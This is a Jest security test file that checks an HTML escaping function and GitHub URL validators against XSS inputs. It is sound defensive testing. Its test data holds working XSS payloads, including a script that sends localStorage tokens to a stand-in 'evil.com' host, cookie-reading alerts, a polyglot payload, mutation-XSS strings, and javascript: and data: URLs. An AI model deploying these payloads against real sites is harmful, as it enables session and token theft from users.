/**
 * Security tests for XSS prevention and URL validation
 */

import { describe, it, expect } from '@jest/globals';
import { escapeHtml, unescapeHtml } from '../shared/sanitize.js';
import { isValidGitHubUrl, isValidGitHubAuthUrl } from '../shared/security.js';

describe('HTML Sanitization', () => {
  describe('escapeHtml', () => {
    it('should escape HTML special characters', () => {
      expect(escapeHtml('<script>alert("xss")</script>')).toBe(
        '&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;'
      );
      expect(escapeHtml('Test & <test>')).toBe('Test &amp; &lt;test&gt;');
      expect(escapeHtml("It's a 'test'")).toBe('It&#039;s a &#039;test&#039;');
    });

    it('should handle empty strings', () => {
      expect(escapeHtml('')).toBe('');
    });

    it('should handle non-string inputs', () => {
      expect(escapeHtml(null)).toBe('');
      expect(escapeHtml(undefined)).toBe('');
      expect(escapeHtml(123)).toBe('');
    });

    it('should prevent XSS in PR titles', () => {
      const maliciousTitles = [
        '<img src=x onerror=alert(1)>',
        '<script>fetch("evil.com?token="+localStorage.token)</script>',
        '"><script>alert(document.cookie)</script>',
      ];

      maliciousTitles.forEach((title) => {
        const sanitized = escapeHtml(title);
        // Tags should be escaped
        expect(sanitized).not.toContain('<script>');
        expect(sanitized).not.toContain('<img');
        expect(sanitized).toContain('&lt;');
        // Verify the dangerous parts are now harmless (escaped)
        if (title.includes('onerror')) {
          expect(sanitized).toContain('&lt;img');
        }
      });
    });

    it('should not modify safe text', () => {
      const safeText = 'Fix authentication bug in user login';
      expect(escapeHtml(safeText)).toBe(safeText);
    });

    it('should escape all five critical HTML entities', () => {
      const input = `& < > " '`;
      const expected = `&amp; &lt; &gt; &quot; &#039;`;
      expect(escapeHtml(input)).toBe(expected);
    });

    it('should handle multiple occurrences of same character', () => {
      expect(escapeHtml('<<<>>>')).toBe('&lt;&lt;&lt;&gt;&gt;&gt;');
      expect(escapeHtml('&&&')).toBe('&amp;&amp;&amp;');
    });

    it('should preserve order in complex strings', () => {
      const input = 'a<b&c>d"e\'f';
      const expected = 'a&lt;b&amp;c&gt;d&quot;e&#039;f';
      expect(escapeHtml(input)).toBe(expected);
    });
  });

  describe('unescapeHtml', () => {
    it('should unescape HTML entities back to original characters', () => {
      expect(unescapeHtml('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;')).toBe(
        '<script>alert("xss")</script>'
      );
      expect(unescapeHtml('Test &amp; &lt;test&gt;')).toBe('Test & <test>');
      expect(unescapeHtml('It&#039;s a &#039;test&#039;')).toBe("It's a 'test'");
    });

    it('should handle empty strings', () => {
      expect(unescapeHtml('')).toBe('');
    });

    it('should handle non-string inputs', () => {
      expect(unescapeHtml(null)).toBe('');
      expect(unescapeHtml(undefined)).toBe('');
      expect(unescapeHtml(123)).toBe('');
    });

    it('should be inverse of escapeHtml', () => {
      const originalStrings = [
        '<script>alert(1)</script>',
        'Test & <test>',
        "It's a 'test'",
        '& < > " \'',
        'Normal text without special chars',
      ];

      originalStrings.forEach((str) => {
        const escaped = escapeHtml(str);
        const unescaped = unescapeHtml(escaped);
        expect(unescaped).toBe(str);
      });
    });

    it('should unescape all five critical HTML entities', () => {
      const input = `&amp; &lt; &gt; &quot; &#039;`;
      const expected = `& < > " '`;
      expect(unescapeHtml(input)).toBe(expected);
    });

    it('should handle multiple occurrences of same entity', () => {
      expect(unescapeHtml('&lt;&lt;&lt;&gt;&gt;&gt;')).toBe('<<<>>>');
      expect(unescapeHtml('&amp;&amp;&amp;')).toBe('&&&');
    });

    it('should not modify strings without entities', () => {
      const safeText = 'This is normal text';
      expect(unescapeHtml(safeText)).toBe(safeText);
    });

    it('should handle partial entities correctly', () => {
      // Entities must be complete to be unescaped
      expect(unescapeHtml('&lt test &gt')).toBe('&lt test &gt');
    });
  });
});

describe('GitHub URL Validation', () => {
  describe('isValidGitHubAuthUrl', () => {
    it('allows the expected GitHub device flow URLs', () => {
      expect(isValidGitHubAuthUrl('https://github.com/login/device')).toBe(true);
      expect(isValidGitHubAuthUrl('https://github.com/login/device?user_code=ABCD-EFGH')).toBe(true);
    });

    it('rejects unexpected hosts or paths', () => {
      expect(isValidGitHubAuthUrl('https://gist.github.com/login/device')).toBe(false);
      expect(isValidGitHubAuthUrl('https://github.com/settings/applications')).toBe(false);
      expect(isValidGitHubAuthUrl('javascript:alert(1)')).toBe(false);
    });
  });
});

describe('URL Validation', () => {
  describe('isValidGitHubUrl', () => {
    it('should accept valid GitHub URLs', () => {
      const validUrls = [
        'https://github.com/owner/repo',
        'https://github.com/owner/repo/pull/123',
        'https://github.com/owner/repo/issues/456',
        'https://gist.github.com/user/abc123',
      ];

      validUrls.forEach((url) => {
        expect(isValidGitHubUrl(url)).toBe(true);
      });
    });

    it('should reject non-HTTPS URLs', () => {
      expect(isValidGitHubUrl('http://github.com/owner/repo')).toBe(false);
    });

    it('should reject javascript: URLs', () => {
      expect(isValidGitHubUrl('javascript:alert(1)')).toBe(false);
    });

    it('should reject data: URLs', () => {
      expect(isValidGitHubUrl('data:text/html,<script>alert(1)</script>')).toBe(false);
    });

    it('should reject non-GitHub domains', () => {
      expect(isValidGitHubUrl('https://evil.com')).toBe(false);
      expect(isValidGitHubUrl('https://github.evil.com')).toBe(false);
    });

    it('should handle invalid URLs', () => {
      expect(isValidGitHubUrl('not a url')).toBe(false);
      expect(isValidGitHubUrl(null)).toBe(false);
      expect(isValidGitHubUrl(undefined)).toBe(false);
    });
  });
});

describe('XSS Attack Scenarios', () => {
  it('should prevent javascript: URL injection', () => {
    expect(isValidGitHubUrl('javascript:alert(document.cookie)')).toBe(false);
    expect(isValidGitHubUrl('javascript:void(0)')).toBe(false);
    expect(isValidGitHubUrl('JAVASCRIPT:alert(1)')).toBe(false);
  });

  it('should prevent data: URL injection', () => {
    expect(isValidGitHubUrl('data:text/html,<script>alert(1)</script>')).toBe(false);
    expect(isValidGitHubUrl('data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==')).toBe(false);
  });

  it('should prevent XSS through event handlers in text', () => {
    const attacks = [
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<body onload=alert(1)>',
      '<iframe onload=alert(1)>',
      '<input onfocus=alert(1) autofocus>',
    ];

    attacks.forEach((attack) => {
      const sanitized = escapeHtml(attack);
      // Tags should be escaped, preventing execution
      expect(sanitized).not.toContain('<img');
      expect(sanitized).not.toContain('<svg');
      expect(sanitized).not.toContain('<body');
      expect(sanitized).not.toContain('<iframe');
      expect(sanitized).not.toContain('<input');
      expect(sanitized).toContain('&lt;');
      expect(sanitized).toContain('&gt;');
      // Attribute names like "onerror" are harmless once tags are escaped
    });
  });

  it('should prevent style-based XSS', () => {
    const attacks = [
      '<style>body{background:url("javascript:alert(1)")}</style>',
      '<div style="background:url(\'javascript:alert(1)\')">',
      '<link rel="stylesheet" href="javascript:alert(1)">',
    ];

    attacks.forEach((attack) => {
      const sanitized = escapeHtml(attack);
      expect(sanitized).toContain('&lt;');
      expect(sanitized).not.toContain('<style>');
      expect(sanitized).not.toContain('<link');
    });
  });

  it('should prevent encoded script injection', () => {
    const attacks = [
      '&#60;script&#62;alert(1)&#60;/script&#62;',
      '&lt;script&gt;alert(1)&lt;/script&gt;',
      '%3Cscript%3Ealert(1)%3C/script%3E',
    ];

    attacks.forEach((attack) => {
      const sanitized = escapeHtml(attack);
      // Should double-escape already-escaped entities
      expect(sanitized).not.toContain('<script>');
    });
  });

  it('should handle null byte injection attempts', () => {
    const nullByteAttack = 'normal\x00<script>alert(1)</script>';
    const sanitized = escapeHtml(nullByteAttack);

    expect(sanitized).not.toContain('<script>');
    expect(sanitized).toContain('&lt;script&gt;');
  });

  it('should handle Unicode homograph attacks in URLs', () => {
    // Using lookalike characters
    const homographAttacks = [
      'https://gitһub.com/repo', // Cyrillic 'һ' instead of 'h'
      'https://github.сom/repo', // Cyrillic 'с' instead of 'c'
    ];

    homographAttacks.forEach((attack) => {
      expect(isValidGitHubUrl(attack)).toBe(false);
    });
  });

  it('should handle deeply nested XSS attempts', () => {
    const nested = '<div><div><div><script>alert(1)</script></div></div></div>';
    const sanitized = escapeHtml(nested);

    expect(sanitized).not.toContain('<script>');
    expect(sanitized).not.toContain('<div>');
    expect(sanitized).toContain('&lt;div&gt;');
    expect(sanitized).toContain('&lt;script&gt;');
  });

  it('should prevent polyglot XSS payloads', () => {
    const polyglot =
      "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>";
    const sanitized = escapeHtml(polyglot);

    // All tags should be escaped
    expect(sanitized).not.toContain('</script>');
    expect(sanitized).not.toContain('<svg');
    expect(sanitized).toContain('&lt;/script&gt;');
    expect(sanitized).toContain('&lt;');
    expect(sanitized).toContain('&gt;');
    // Quotes should be escaped
    expect(sanitized).toContain('&#039;');
    expect(sanitized).toContain('&quot;');
  });

  it('should handle CRLF injection attempts', () => {
    const crlfAttack = 'normal\r\n<script>alert(1)</script>';
    const sanitized = escapeHtml(crlfAttack);

    expect(sanitized).not.toContain('<script>');
    expect(sanitized).toContain('&lt;script&gt;');
  });

  it('should prevent mutation XSS (mXSS)', () => {
    const mxssPayloads = [
      '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
      '<form><math><mtext></form><form><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=x>">',
    ];

    mxssPayloads.forEach((payload) => {
      const sanitized = escapeHtml(payload);
      // All tags should be escaped
      expect(sanitized).not.toContain('<img');
      expect(sanitized).not.toContain('<noscript>');
      expect(sanitized).not.toContain('<form>');
      expect(sanitized).not.toContain('<svg>');
      expect(sanitized).toContain('&lt;');
      expect(sanitized).toContain('&gt;');
      // Once tags are escaped, attribute names are harmless
    });
  });
});
